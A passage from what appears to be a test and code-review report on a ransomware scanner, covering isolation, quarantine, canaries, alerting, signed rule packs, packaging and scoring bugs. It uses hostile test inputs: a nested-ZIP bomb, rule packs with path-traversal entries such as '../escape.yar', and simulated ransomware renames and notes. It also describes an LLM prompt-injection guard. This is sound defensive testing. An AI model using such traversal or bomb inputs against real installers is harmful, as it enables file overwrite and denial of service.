| Sandbox | marker files | task created, `reported`, malscore 9.0, ransomware signature: `sandbox_ransomware_behaviour` 80; provenance `sandbox`, `file` | `notes.txt`, `plain.js` | malscore 0, no points |
| VirusTotal | `vt_bad.pdf` (stand-in: 40 malicious, 2 suspicious of 70) | `virustotal` 48, `x-apikey` sent | `vt_unknown.pdf`, `notes.txt` | `not_found`, not uploaded ("Upload is disabled for privacy"), scan `complete` |
| OCR | see below | | | |

All 11 scans: exit 0, records valid against the schema.

VirusTotal needed a second run. The driver of the first run set
`CONFIG["virustotal_api_url"]` to the stand-in. That setting is not read anywhere
(`engine/external.py` writes the VirusTotal URLs in full: CR-11), so the isolated
workers looked up the SHA-256 of the 8 synthetic inputs at virustotal.com with the dummy
key. VirusTotal refused them (`API Error: 401`). Each scan then read `partial` with the
reason `virustotal failed: API Error: 401`, which is the documented behaviour for a
failed lookup. Only hashes were sent; no file content left this Mac. The second run
used `ISOLATE_SCANS=0` and a driver that rewrote `https://www.virustotal.com` to the
stand-in and refused every other non-local address; the stand-in log shows the three
look-ups.

OCR, after decision 3 (Tesseract 5.5.5 and poppler 26.12.0 from Homebrew, 2026-12-08).
Two image-only PDFs were rendered with Pillow at 200 dpi; `pypdf` extracts no text from
either. One shows a ransom note with the marker; the other shows a lunch menu. Runs
were in process with the stand-ins, as above.

| Run | `scanned_marker.pdf` | `scanned_plain.pdf` |
|---|---|---|
| `LLM_PROVIDER=ollama` (stand-in) | "Using OCR fallback" logged; the OCR text reached `/api/chat` (marker seen); `llm_semantic` 21.6, `Low` 22, `complete`; no YARA match | OCR ran; LLM not malicious; `Clean` 0 |
| `LLM_PROVIDER=none` | no OCR; `Clean` 0, `complete`, no incomplete reason | |

`--capabilities` lists no OCR entry with Tesseract installed. CR-12: OCR depends on the LLM
setting, its text reaches only the LLM, and an unread image-only PDF reads complete.

### Part 2.9: F4 scoring and scan status (Python 3.14.2)

`--scan-now --jsonl` on one folder, from a detached worktree of `f56bfd0`, with the same
isolation as part 2.1 (`FILE_EXTENSIONS` was the default list plus `.txt`, `.md` and `.lnk`).
The folder held:

- every example in `tests/fp_examples.py` and `tests/sy_examples.py`, written to disk;
- a ZIP whose member uses a password not on the candidate list;
- a `.docx` cut in half, and a ZIP missing its last 200 bytes;
- a PDF with 247,500 characters of text.

The corpus scores were checked in part 2.1.

| Check | Result |
|---|---|
| `fp_examples` (14 files) | every harmful file `High` or `Critical` with its expected rule; no harmless file `High` or `Critical` (the advisory reads `Medium` 40, as allowed) |
| `sy_examples` (20 files) | every harmful file at its expected verdict (S-Y1 `Medium`, the rest `High` or `Critical`). Harmless: none `High` or `Critical`, except the 3 files the tests list as ambiguous (`rotate_logs.ps1` `Medium`, `backup_prefreeze.bat` and `backup_agent.exe` `High`) |
| PDF over 200,000 characters | `partial`: "PDF text after the first 200,000 characters not read" |
| Truncated ZIP | `partial`: "zip content was not opened (damaged, truncated ...)" |
| Truncated `.docx` | `partial`: macro and document text not read, each with its reason |
| ZIP with an unknown password | `locked`: "encrypted member not opened (password unknown)", `High` 55 |
| `failed` | part 2.1: workers that cannot start give `Clean (failed scan)` and exit 3 |
| Verdict and band | all 129 records of parts 2.2 to 2.9: `verdict` equals the band of `risk_score` (`detectors/scoring.py` `BANDS`), and `verdict_label` starts with `verdict` |

All 38 records valid against the schema; exit 0. LNK files and the two `.exe` examples
read `unsupported` (no type-specific parser; YARA still runs on them), which is what
they are.

### Part 2.10: F5 isolation and limits (Python 3.14.2)

`--scan-now --jsonl` from a detached worktree of `cfa0edd`, with the same isolation as
part 2.1 and isolated workers (the default). The Ollama stand-in of part 2.8 waited
60 s before it answered any text with `SLOW-MARKER`.

| Run | Result |
|---|---|
| Slow layer: `SCAN_TIMEOUT_SECONDS=8`, `slow.txt` and `fast.txt` | the LLM request got the time left (read timeout 7.0 s). `slow.txt` read `Clean (partial scan)` with reason "llm failed: Local LLM (Ollama) unreachable ..." (the cause was a timeout: CR-13). `fast.txt` was `complete`. The run took 11 s, exit 0 |
| 30 nested ZIPs, a batch file at the bottom | unpacking stopped at depth 3 (`zip_bomb_reason` "nested deeper than 3 levels"), `archive_zip_bomb` 60, `partial`, `Critical` 100, 4 s. Reason text "unpacking stopped at the size limits (zip bomb)" (CR-13). Two levels: `complete`, member scanned, `Critical` 100 |
| Worker killed: 6 files, `SIGKILL` to the worker that held the stand-in connection for `f2.txt` | `f2.txt` `Medium (failed scan)`, `failed`, reason "the worker process died (exit code -9)". The other 5 were `complete`. Exit 0 (CR-1); no worker process afterwards |
| Worker killed early: 41 files | the worker set changed from 4 PIDs to a new PID; 40 `complete`, 1 `failed`. Exit 0; no worker process afterwards |

That the parent parses nothing is covered by `tests/test_isolation_policy.py` (part 1.2);
it was not observed separately here. Runaway memory stays with CI and the VM, as the
plan says.

### Part 2.11: F6 quarantine and keys (Python 3.14.2)

CLI from a detached worktree of `16468b5`, with the isolation of part 2.1. Three
temporary homes (A, B, C) stood for three machines. Inputs were corpus `notes.txt`
and `invoice.pdf`, and the passphrases were test values.

| Run | Result |
|---|---|
| `--quarantine` (A) | original removed. `.quar` starts `HRDQV1`, and neither the note text nor `MZ` appears in it. Metadata keeps path, SHA-256, size and mode. Key file and vault files 0600 (folders 0755: CR-14). Exit 0 |
| `--list-quarantine` | id, time, original path and reason per item |
| `--restore ID` | back at the original path, same SHA-256 |
| `--restore ID` when a new file is at the original path | new file kept; item restored beside it as `note1.txt.restored-<id>`, same SHA-256 |
| `--restore ID --restore-to PATH` | same SHA-256; an existing destination is kept and the item goes beside it (`.restored-<id>`) |
| restore of a vault file with one bit flipped | "Vault authentication failed ...", no output file, exit 1 |
| unknown id; `--quarantine` of a missing file | error, exit 1 |
| `--export-key` (`HRD_KEY_PASSPHRASE`) | file 0600, header `HRDQK1`, raw key not inside it; fingerprint shown. A 5-character passphrase is refused, exit 1, no file |
| `--import-key` with a wrong passphrase (B) | "Wrong passphrase, or the key backup was modified", exit 1 |
| `--import-key` on B (no key), then restore of an item copied from A | key installed, same fingerprint; restored with the same SHA-256 |
| C with its own key: restore of A's item | "Vault authentication failed" (different key) |
| C: `--import-key` without `--replace-key` | refused: "A different quarantine key is already installed ...", exit 1 |
| C: with `--replace-key` | replaced; old key kept as `quarantine.key.bak-<time>` (0600); A's item restored with the same SHA-256 |

### Part 2.12: F7 canaries and containment (Python 3.14.2)

CLI from a detached worktree of `8efad2b`, with the isolation of part 2.1.
`CANARY_RESPONSE` was empty, so no response action ran. Canaries went only into two
temporary folders.

| Run | Result |
|---|---|
| `--deploy-canaries d1 d2` | 3 decoys per folder (`!000_Finance_Records_Backup.docx`, `!000_Signed_Contracts_Archive.pdf`, `!000_Asset_Inventory.csv`); existing files untouched |
| `--verify-canaries`, untouched | "6/6 canaries intact", exit 0 |
| a canary rewritten with random bytes | `[encrypted]` "rewritten with high-entropy data (format now 'unknown', expected 'zip')", exit 2, `canary_alert_<time>.txt` written |
| a canary renamed to `.docx.lockbit` | `[renamed]` "... appeared beside it - typical of ransomware appending its extension", exit 2 |
| `HOW_TO_DECRYPT.txt` created beside the canaries | `[ransom_note]`, exit 2, alert file |
| a canary deleted | `[deleted]`, exit 2, alert file with the containment advice |
| `--remove-canaries`, all intact | every decoy removed, folders as before, registry empty |
| `--remove-canaries` after a rewrite or rename | intact decoys removed; the changed file kept with a log warning (FI-3) and the `.lockbit` copy left without a word: CR-15 |
| `pytest tests/test_containment.py tests/test_canary*.py` | 59 passed, 2 skipped (Windows Restart Manager, `icacls`) |

A first rename attempt was invalid. A changed decoy from the previous step was still in
place, because removal keeps changed files, so the new deployment skipped that path. The
rename test was repeated on a fresh deployment.

### Part 2.13: F8 alerts and delivery (Python 3.14.2)

`--scan-now --jsonl` from a detached worktree of `b9471ee`, with the isolation of part
2.1. Three local stand-ins on 127.0.0.1 only: a webhook receiver (plain HTTP, checks the
HMAC signature), an SMTP server with implicit TLS and AUTH, and an S3-style HTTPS endpoint.
The TLS stand-ins used a throwaway test CA (`SSL_CERT_FILE` for SMTP, `CLOUD_CA_BUNDLE`
for the upload). Every secret was a dummy value with a unique marker. The outbox was
flushed with an in-process call to `core.outbox.flush_pending`, and the upload with
`core.cloud.run_uploads`. These are the calls the background service makes every minute
and every 5 minutes.

| Run | Result |
|---|---|
| 14 corpus files, all receivers up | 12 results (8 at High or above). 8 webhook alerts, each signed (`X-Aegis-Signature` verified) with `Idempotency-Key` equal to `alert_id`. Exit 0 |
| e-mail in the same run | the first try failed `SSLCertVerificationError`: the test certificate had no Authority Key Identifier, which Python 3.14 requires. That was a setup fault, and the scanner was right to refuse it. After a fixed certificate, one flush delivered all 8 e-mails over TLS with AUTH. Each one held fields only: kind, verdict, risk band, file name, SHA-256, time, scan id, reason codes, alert id |
| cloud upload | 1 redacted report (`"redacted": true`, file names pseudonymised) stored with a SigV4 signature, `If-None-Match: *` and a SHA-256 checksum; spool empty afterwards |
| Leak check over every webhook body, e-mail, uploaded object, outbox file and JSON Lines file | none of the 4 dummy secrets (webhook, SMTP, cloud key and key id), and no app-data, outbox, spool or temporary work folder. The webhook payload carries the scanned file's own path, as documented |
| Outage: webhook and SMTP stopped, 4 files (2 at High or above) | both alerts queued for both channels, "retry in 30s" warnings, exit 0. A flush before 30 s sent nothing (`waiting 4`) |
| Recovery | after 30 s, e-mail delivered. The webhook stand-in had failed to restart (a stand-in fault), so the webhook retry failed and backed off to 60 s. After 60 s, both webhooks were delivered with valid signatures. A further flush sent nothing: each alert went out once per channel |
| Failed scan: the worker on `slow.txt` killed (`SIGKILL`) while it waited on a slow LLM stand-in | `slow.txt` `Medium (failed scan)`. A `scan_failed` notice went out on the webhook (`detection: false`, reason "the worker process died (exit code -9)") and by e-mail. Exit 0 (CR-1) |
| Partial scan that is not a CHM: `cut.docx` (truncated), `Low` 15 `partial` | no notice on any channel. Only CHM gaps notify (`incomplete_alert`): CR-16 |
| `--jsonl` pointing at a folder | refused at start: "JSONL_PATH=... is a folder, not a file", exit 2 |
| `--jsonl` pointing at a read-only file | logged "could not be written: Permission denied"; the alert was still delivered; exit 0: CR-17 |
| JSON Lines output (runs 1 to 3) | 18 records, schema-valid, no duplicates |
| Folder modes | `outbox`, `pending`, `sent` and the cloud spool are 0700 |
| `pytest` alert, failed-scan, incomplete-scan, output-failure, cloud and output/API tests | 155 passed |

Not covered here: real SMTP providers, webhook services and S3 (as the plan says). The
CHM incomplete-scan notice is covered by `tests/test_incomplete_scan_alert.py` only.

### Part 2.14: F9 monitoring and the service (Python 3.14.2)

CLI from a detached worktree of `0f56c8d`, with the isolation of part 2.1. Local
stand-ins on 127.0.0.1 only: an IMAP server with implicit TLS (test CA through
`SSL_CERT_FILE`, a dummy password), and the slow Ollama stand-in of part 2.10 (60 s
before it answers text holding `SLOW-MARKER`). Canaries went only into a temporary
folder; `CANARY_RESPONSE` was empty.

| Run | Result |
|---|---|
| `--scan-imap`, 2 messages | both scanned (`INBOX UID 1` Critical, `UID 2` Clean), exit 0. State `last_uid` 2. The stand-in log shows `EXAMINE`, `UID FETCH ... (RFC822.SIZE)` and `(BODY.PEEK[])` only: no `STORE`, nothing marked read |
| `--scan-imap` again | "No new messages in INBOX". The search `UID 3:*` returned UID 2, as RFC 3501 says, and it was not scanned again |
| a third message added, `--scan-imap` | only `UID 3` scanned; `last_uid` 3 |
| IMAP result fields | `file_path` is `imap://reader@example.test@localhost/INBOX;UID=n` with no password. But `scan_results.mail.attachment_results[].name` holds the temporary folder of the fetched message (`/var/folders/.../hrd_imap_<random>/1.eml!/Remittance.pdf`), in the JSON Lines record and the report. The folder itself was removed: CR-18 |
| `--background`, `WATCH_DIRS` a temporary folder: a new PDF | scanned once (`Critical` 100) |
| the PDF renamed | scanned again under its new name (duplicates are matched per path) |
| `touch` with no change | not scanned again |
| a `.docx` written in 3 parts 1 s apart (settle time 2 s) | one scan, of the whole file (36 657 bytes, `High` 65, `complete`) |
| the content of a watched file changed | scanned again (`Low` 15) |
| a writer that paused 5 s halfway | two scans: the half file (`Low` 15 `partial`, 18 469 bytes), then the whole file (`High` 70 `complete`). This is expected from the settle time |
| a `.tmp` file and a link to a file outside the folder | neither scanned |
| `--background` with canaries, the LLM stand-in holding a 62 s scan of `slow.txt`; a canary rewritten 3 s into the scan | the real-time watcher tripped 1 s later (`CANARY TRIPWIRE TRIGGERED`, alert file). The 1-minute scheduled check also ran and reported at 04:22:00, while the scan was still running (it ended at 04:22:01). One alert file, though the log repeats the CRITICAL lines every minute while the canary stays changed |
| `IMAP_CHECK_MINUTES=1` in the same service, a fourth message added | the next check scanned 1 new message (`INBOX UID 4`); the check after it scanned 0 |
| stopping the service | Ctrl+C could not be sent: a background job of a non-interactive shell ignores SIGINT. `SIGTERM` ended it with no worker left, but with no "stopped" line, and the `finally` that stops the monitor and the job threads did not run: CR-19 |
| `pytest` folder monitor, background reliability and scheduler, canary watch, mailbox | 43 passed |

An unscanned batch member retried alone (no isolated worker could start) was not caused
on this Mac. `test_a_partly_unscanned_batch_still_delivers_what_was_scanned` covers it,
and it passed. Every pytest run leaves one `hrd_test_home_*` folder in the temporary
folder: CR-20. Real IMAP servers are not covered here, as the plan says.

### Part 2.15: F10 REST API and intel (Python 3.14.2)

`aegis-api` and `aegis-intel` from a detached worktree of `3fb48b1`, with the isolation
of part 2.1 and freshly generated test tokens. The API listened on 127.0.0.1 only, with
`AEGIS_API_MAX_UPLOAD_MB=1` and `AEGIS_API_AUTH_LOCKOUT_SECONDS=20`; intel listened on a
Unix socket in a mode-0700 folder, with the Ollama stand-in of part 2.10 as its LLM
(`AEGIS_INTEL_MAX_UPLOAD_MB=1`, `AEGIS_INTEL_BURST=5`). uvicorn 0.54.0.

| Run | Result |
|---|---|
| `/health`, `/ready` without a token | 200 `{"status":"ok"}`; `/ready` gives only `{"ready":true}` |
| `/version`, `/schema`, `/metrics`: no token, a wrong token, the token | 401, 401, 200 each. `/ready` with the token adds the checks and layer states |
| `POST /scan` headers plus 1 KB of a 900 KB body, then a stall | no token or a wrong token: 401 at once (0.00 s), so the body was not read. With the token the server waits for the body (no answer in 15 s), as designed |
| uploads over the limit | 1.1 MB file: 413 "file larger than 1 MB" (the check on the stored file); 3 MB, with and without chunked encoding: 413 "request body larger than 1114112 bytes" in under 3 ms, before parsing; 1.1 MB with no token: 401. No `aegis_api_*` work folder left |
| 7 wrong tokens in a row | 401 five times, then 429. The right token while locked: 429 with `Retry-After: 20`; `/ready` with the token: 429; `/health`: 200. After 21 s the token works again |
| 15 quick requests with the token | 10 x 200, then 429 (burst 10) |
| 40 quick `/ready` requests without a token | 30 x 200, then 429 (per-address burst 30); `/health` still 200 |
| two stalled uploads with the token, then a third scan | 503 "scanner busy" with `Retry-After: 5`; once the stalled clients closed, the next scan got 200 |
| the 13 corpus files through `/scan` | 13 results, all valid against `api/scan_result.schema.json`; `file_path` and `file_name` are the upload's name; no work-folder path in any result; verdicts match the CLI of part 2.9 |
| intel: `/v1/capabilities` with no token, a wrong token, the token | 401, 401, 200 (no secret in the answer) |
| intel: 500 KB body with a wrong token | 401 |
| intel input checks | an extra field, 8 001 characters of content, a body that is not JSON, `task_id: true`, a hash that is not 64 hex digits: 422 each. A 1.2 MB body: 413. VirusTotal, sandbox and e-mail not configured: 403 |
| intel LLM | the stand-in answered; the same text again came from the cache (`"cached": true`, no second request to the stand-in) |
| intel rate limit, 8 quick capability requests | 5 x 200, then 429. 30 wrong tokens: 30 x 401 (no lockout on intel; the socket folder is the access control) |
| the analysis-side client against a hostile socket: a 2 MiB reply, 3 MiB with no length, 2 MiB chunked, a lying length, gzip | each refused (over the 1 MiB limit, not JSON, or unsupported encoding); intel reads as unreachable. A small honest reply is accepted |
| the API with `AEGIS_INTEL_SOCKET` and `LLM_PROVIDER=none` (the Docker layout) | `/version` shows `llm: ollama (local) via intel`; scans that reach the LLM layer have `chatgpt_analysis`, and the stand-in logged the requests |
| intel stopped, the API still running | a scan returns `partial` with "LLM analysis through the intel service failed", which is right. But `/ready` still shows `llm: up ... via intel`: the client caches the first capabilities answer for the life of the process. CR-22 |
| SIGTERM to the API | the server logged its shutdown, but the two spare workers' `aegis_worker_<pid>_*` folders stayed (reproduced twice). uvicorn re-raises the signal after shutdown, so `atexit` (`service.close`) does not run. No worker process was left; the next start's sweep removes the folders. CR-21 |
| `pytest` API auth, upload auth, outputs and API, intel reply limit, intel service, intel TLS, closed limits | 159 passed |

The Docker and Kubernetes layouts are checked in part 2.20 (F15), as the plan says.
The intel socket file is created mode 0666; the Dockerfile puts it in
`/run/aegis/intel`, mode 0750 `intel:intel-clients`, so only the analysis service's group
reaches it.

### Part 2.16: F11 rule packs (Python 3.14.2)

`tools/rulepack.py` and `--update-rules` from a detached worktree of `4a39638`, with the
isolation of part 2.1. Two throwaway Ed25519 key pairs (k1, k2) made in a temporary
folder; the keys were never written to the repository. The test pack adds one inert
rule, `Review_Pack_Marker_2216`, that matches the text `AEGIS-PACK-MARKER-2216`; a
plain text file holding it was the scan target.

| Run | Result |
|---|---|
| baseline scan | `Clean` 0, rules `bundled with 4.9.0`, marker rule not hit |
| `verify`: the k1 pack with k1, with k2; a tampered copy with k1 | OK (version 2026.12.8, 6 files); "signature does not match any trusted key"; the same |
| install with `RULEPACK_PUBLIC_KEYS` empty | refused: "no trusted public key configured", exit 1 |
| an unsigned pack | refused: "signature file missing", exit 1 |
| a pack signed by k2 with only k1 trusted; a tampered pack | refused: "signature does not match any trusted key", exit 1 |
| a signed pack whose rules do not compile | refused: "rules do not compile"; the `.staging-*` folder was removed |
| after the five refusals | still `Clean` 0 with the bundled rules: the active rules did not change |
| the valid pack 2026.12.8 | installed (exit 0); the next scan: `High` 65, `provenance.rules` "rule pack 2026.12.8", marker rule hit. `active.json` records the version and the signer fingerprint |
| the same pack again; an older signed pack 2026.12.7; the older pack with `--allow-downgrade` | refused: "not newer than installed 2026.12.8" twice; `--allow-downgrade` refused with the pointer to a signed rollback. The rules stayed 2026.12.8 |
| `rollback` of a signed pack of the bundled rules as 2026.12.12, signed with k1 | installed; `active.json` has `rollback_of: 2026.12.5`; the marker rule no longer hits (`Clean` 0) |
| the key removed (`RULEPACK_PUBLIC_KEYS` empty) | the scanner uses the bundled rules and warns "signed by key ..., but no key is configured ... not used", on the console and in the log |
| only k2 trusted (the active pack's signer is untrusted) | bundled rules, with "which is no longer trusted: not used" on the console and in the log; a k2 pack 2026.12.9, older than the untrusted 2026.12.12, then installs, as the compromise-recovery steps say |
| validly signed hostile packs (k2): `../escape.yar`, `rules/../../escape2.yar`, an absolute path, a symbolic link, a hard link, a file not in the manifest, a hash mismatch, `bin/run.sh`, version `../../2026` | each refused ("unsafe entry", "manifest does not list exactly the files", "hash mismatch", "unexpected file", "not numeric"); no file was written outside the `rulepacks` folder |
| a validly signed pack with version `9999.1` | installed. This is the compromised-key case of RULE_PACKS.md: the remedy is to remove the key, shown above |
| `pytest tests/test_rulepack.py` | 54 passed. A running scanner picking up a new pack before its next scan is covered by `tests/test_cache_keys.py::test_rule_change_on_disk_is_used_by_the_next_scan` |

The signature is checked before the archive is opened, so only a trusted signer can make
the installer expand a pack (members are capped at 2,000 files of 20 MiB each, with no
cap on the total). That is within the trust model and is not recorded as a finding.
No new finding in this part.

### Part 2.17: F12 GUI (Python 3.14.2)

From a detached worktree of `5fb049c`, with the isolation of part 2.1, on the Mac's own
display (1440 x 900). The hands-on pass on screen (decision 4) was not done: the owner
was away.

| Run | Result |
|---|---|
| `RUN_GUI_TESTS=1 pytest tests/test_gui_smoke.py` | 4 passed |
| `pytest tests/test_gui_delivery.py tests/test_gui_integration.py` | 16 passed |
| `.github/desktop/gui_tour.py` at scale 1, 1.25 and 1.5 | exit 0 each. Verdicts `invoice.pdf` Critical, `notes.docx` Clean, `statement.eml` Critical; all 10 pages shown; no clipped label. At 1.25 and 1.5 the window was fitted to the screen (1440 x 820), below the app's minimum (1280 x 825 and 1536 x 990), so cut-off labels would be recorded, not counted; none was found |
| the tour's screenshots | not valid evidence. All 32 images showed another application's window (Finder) that was in front of the app: `shot()` grabs the screen area where the window is, and `app.lift()` did not bring it in front on macOS. The images held private file names, so they were deleted at once; none left the scratchpad. CR-23 |
| temporary folders | each tour run leaves an `aegis_gui_tour_*` folder (10 older ones remain from earlier runs; the 3 from this part were removed). CR-23 |

The verdicts and the label measurements come from the widgets, not from the images, so
they stand. Settings saved and read back are covered by the GUI tests above. A visual
check of the pages still needs decision 4: the owner, or Claude with screenshots once
the window is reliably in front.

### Part 2.18: F13 tools (Python 3.14.2)

From a detached worktree of `8d16558`, with the isolation of part 2.1. Synthetic inputs:
5 inert lures from the corpus as "malicious" (folders `FamA`, `FamB`), 4 benign corpus
files, a labels file, and an mbox of 3 messages (one repeated). `rulepack.py` was run
in part 2.16.

| Tool and run | Result |
|---|---|
| `evaluate.py --malicious --benign --labels` (labels `sha256,family`, as `build_fuzzy_db.py` documents) | exit 0; 5 malicious and 3 benign measured (`.txt` skipped as unsupported); 100 % detection, 0 % false alarms; 2 partial scans reported apart. But "Malicious files without a family label: 5 of 5": `tools/splits.load_families` takes the family from the third column (`sha256,type,family`), so a two-column file gives no labels, with no warning. CR-24 |
| the same with `sha256,type,family` | 0 of 5 unlabelled; the family table and the 15 % warning appear |
| `evaluate.py --split test` | exit 0; only the test part (0 malicious, 2 benign with this seed) |
| `evaluate.py`, a `--malicious` folder that does not exist | exit 0, and a report saying "Malicious files scanned: 0". CR-24 |
| `evaluate.py`, a `--labels` file that does not exist | exit 0, labels silently empty. CR-24 |
| `evaluate.py`, empty folders | exit 1, "No supported files found." |
| `calibrate_weights.py` | exit 0; `features.jsonl`, `weights.json`, `weights.override.yaml` and `summary.md` in the output folder only. `detectors/indicators.yaml` and `detectors/scoring.py` unchanged (SHA-256 before and after), and `git status` clean |
| `calibrate_weights.py --features-in` (re-use) | exit 0 |
| `calibrate_weights.py`, a `--malicious` folder that does not exist | exit 0 and a report on 3 files with "detection 0.0 %". CR-24 |
| `calibrate_weights.py --features-in` a missing file | exit 1 with a Python traceback (`FileNotFoundError`). CR-24 |
| `calibrate_weights.py` with no input | exit 2, a clear usage error |
| `build_fuzzy_db.py` (folder families; then labels and `--benign`; then `--merge`) | 4 signatures (1 file too small); with `--benign`, 1 signature that matched a benign file dropped and listed in `*.benign-matches.local.json`; the merge adds 1 new and counts 3 duplicates. The output holds digests, SHA-256 and family names only |
| `build_fuzzy_db.py`, a missing folder; a `--merge` file that is not JSON | exit 2 "not a folder"; exit 1 with a Python traceback (`JSONDecodeError`). CR-24 |
| `profile_layers.py` a folder; `--list` with a missing entry; no input | per-layer times, slowest files and verdicts, `--out` JSON; the missing entry counted as 1 error; exit 2 "no files" |
| `mbox_to_eml.py` | 2 messages written, 1 duplicate skipped; `--limit 1` writes 1; a missing mbox and a PDF exit 1 with 0 written |
| `pytest` calibrate, evaluation, fuzzy db, mbox, profile and tools-path tests | 31 passed |

### Part 2.19: F14 packaging (Python 3.14.2, macOS arm64)

From a detached worktree of `6a811ed`, with the isolation of part 2.1. The clean venv
was made with `uv` from Python 3.14.2 and filled from the hash-pinned
`requirements.lock` (packages missing from the local cache came from PyPI).

| Run | Result |
|---|---|
| `pip wheel --no-deps .` | `hybrid_ransomware_detector-4.9.0-py3-none-any.whl` (533 KB, 112 entries): the 5 YARA files under `aegis_sentinel_rules/`, `api/scan_result.schema.json`, entry points `hrd-scanner`, `hrd-scanner-gui`, `aegis-api`, `aegis-intel`. No `.env`, key, test or cache file |
| `uv pip install --require-hashes -r requirements.lock` into the clean venv | failed: `yara-python` 4.5.4 has no macOS wheel for Python 3.14 and builds from source; the build is universal2 (arm64 + x86_64) and compiles against Homebrew's default OpenSSL, now 4.1.0, where `ASN1_STRING` is opaque (`incomplete definition of type 'ASN1_STRING'`). CR-25 |
| the same with `ARCHFLAGS="-arch arm64"` and `CFLAGS`/`LDFLAGS` for `openssl@3` (3.5.9) | installed; `yara` 4.5.4 imports. This Mac's project venv was built the same way (its `yara` links `openssl@3`) |
| the wheel installed, `hrd-scanner --version` from a folder outside the repository | `hybrid-ransomware-detector 4.9.0` |
| `hrd-scanner --capabilities cli` | every production layer `up` (YARA included), `production_problems` empty; emulation, LLM, VirusTotal and sandbox disabled as configured |
| `hrd-scanner --scan-file` 4 corpus files | `invoice.pdf` Critical 100, `clean.docx` Clean 0, `setup.exe` Low 20, `lure.eml` Critical 100; `provenance.rules` bundled, 5 files: the rules load from the installed package |
| `python build.py` | exit 0. The smoke test passed: `--version` 4.9.0, `clean.pdf` Clean, `invoice.pdf` Critical, every production layer up (YARA 5 rule files, QR through pyzbar), the GUI toolkit bundled. `dist/hrd-scanner-4.9.0-macos-arm64.tar.gz` (260.5 MB); `SHA256SUMS` verifies |
| the archive's contents | 8,417 entries; names that look like secrets are only library CA bundles (`certifi`, `botocore`) and AWS SDK metadata; no `.env`, key or report |
| the built `hrd-scanner` on 6 corpus files | `invoice.pdf` Critical 100, `clean.docx` Clean 0, `setup.exe` Low 20, `parcel.zip` Critical 100, `lure.msg` Critical 100, `budget.xlsx` High 70: the same as the CLI in part 2.9 |
| `pytest tests/test_packaging.py tests/test_macos_packages.py` | 71 passed |

Windows and Linux binaries are left to the release workflow, as the plan says. The build
folders stayed in the worktree, which was removed after this part.

### Part 2.20: F15 Docker deployment (not run on this Mac)

Docker Desktop was not running (`docker info`: no socket at `~/.docker/run/docker.sock`),
and starting it is the owner's decision (decision 3), which was still open. Without
it the `compose` plugin is not available either, so `docker compose build`,
`docker compose config` and `deploy/check-deployment.sh` were **not run**. What ran
without a daemon, from a detached worktree of `45075b1`:

| Run | Result |
|---|---|
| `pytest tests/test_deploy_env_version.py tests/test_deploy_settings.py tests/test_deployment.py` | 39 passed |
| `bash -n` on `deploy/backup.sh`, `deploy/restore.sh`, `deploy/check-deployment.sh`, `deploy/kubernetes/verify-cluster.sh`, `deploy/kubernetes/content-update.sh` | no syntax error. `shellcheck` and `hadolint` are not installed here |

Part 3.6 reads these scripts. The deployment checks still need either Docker Desktop
started by the owner or the `docker` and `k8s-verify` workflows in CI.

### Part 3.1: R1 review of `scoring.py`, `signals.py`, `indicators.yaml`

Read at `3f43378` with the six questions of the brief (correct, safe against a hostile
file, bounded, tested, clear, nothing unused). Checks run in a scratch folder with the
project venv.

| Check | Result |
|---|---|
| weights used in `scoring.py` against `indicators.yaml` | every `m.W_*` used exists in `weights`, and every weight is used; every indicator name emitted has an entry in `indicators`, and every entry is emitted; no category differs between the code and the registry |
| caps and the semantic-only rule | semantic 24 plus statistical 20 is 44, under `semantic_only_max` 49, so the two soft categories together stay Medium; technical, reputation and dynamic count as hard signals, as documented |
| `WEIGHTS_OVERRIDE` values (`Registry.with_overrides` checks only names and dict-or-number shape) | `W_LOCAL_DB: .nan`: a local-database hit scores **49 Medium, `is_malicious` false**. `W_LOCAL_DB: "100"`: scoring raises `TypeError` for any database hit. `W_YARA.high: -500`: risk score -500, verdict "Critical" (`_band` falls through), `is_malicious` false. `W_YARA` with only `high`: every YARA match raises `KeyError: 'medium'`. `check_config` only checks that the file exists. CR-26 |
| `core/sandbox.summarise_report`, the signature severity | `int(s.get("severity") or 1)`: a CAPE report with severity `"high"` or `"2.5"` raises `ValueError`, so the whole report is lost, not just that field. CR-27 |
| allowlist | the evidence is kept and not scored unless the local database also has the hash; `is_malicious` false. As documented |
| container scoring | an archive, mail, web page or embedded file is scored as its worst member, prefixed; member categories are kept, so the caps and the semantic-only rule still apply |
| clarity | one scorer per layer in `SCORERS`, typed signals with unknown keys refused (`Signals.from_dict`). `_embedded` reuses the indicator name `mail_archive_password_in_body` for a document opened with a password from the message; the label then says "archive" for a document. Minor, noted under CR-26's fix list as a naming clean-up, not a separate finding |

Tests that would catch a regression exist for the scoring rules (`tests/test_scoring*.py`
and the regression corpus); none feeds a bad override or a non-numeric sandbox severity.

### Part 3.2: R1 review of `ml_classifier.py`, `llm_backends.py`

Read at `39d730e`. Checks run with the project venv in a scratch folder.

| Check | Result |
|---|---|
| ML feature extraction bounds | reads at most 8 MiB; windows capped at 2,048; PE sections capped at 96 and imports at 512. A crafted 8 MiB PE with 96 sections of 8 MiB each: `extract_features` 1.44 s (one 8 MiB entropy 0.05 s). Bounded |
| ML model loading | `joblib` (pickle) loads only a file owned by the user or root and not writable by group or others, of the expected format and feature list, saved by the same scikit-learn version; otherwise the rule engine is used and `load_error` says why. Saved models are 0600 |
| ML `entropy_tail` | computed on the last 4 KiB of the first 8 MiB, not of the file, although the module documentation says "the last 4 KiB". For files over 8 MiB, an encrypted tail (intermittent encryption) is not seen by this feature. CR-29 |
| LLM prompt | system role holds the instructions; the document goes in the user role between `<UNTRUSTED_DATA_nonce>` markers with a fresh nonce; temperature 0; JSON asked for. `PROMPT_VERSION` keys the cache to the prompt text |
| LLM failures | an empty, non-JSON or verdict-less reply, an HTTP error or an exception is "no opinion" with `error`, so the scan is `partial`, not clean |
| LLM reply parsing (`_parse_analysis`) | `"is_suspicious": "false"` and `"no"` give `is_malicious` **true** (`bool()` of a non-empty string), with the reply's confidence; `"confidence_score": NaN` becomes 1.0 (`min(1.0, nan)` is 1.0); `explanation` is passed on as any JSON type (a dict was kept) and any length (50,000 characters kept), into the report and JSON Lines. CR-28 |
| LLM output size | OpenAI requests set `max_tokens` 1000; Ollama requests set no `num_predict`, so the reply length is bounded only by the time-out. Part of CR-28 |
| `auto` provider | prefers a reachable local Ollama, falls back to OpenAI only with a key and logs that documents leave the machine. As documented |

The semantic category is capped at 24 points and cannot reach High alone, so CR-28 can
at most add a Low or Medium verdict to a clean file; it is still wrong behaviour.

### Part 3.3: R2 review of `gui.py` and `aegis_gui` outside `pages/`

Read at `71119f6` (`app.py` 572 lines, `detail.py` 524, `formatting.py` 371,
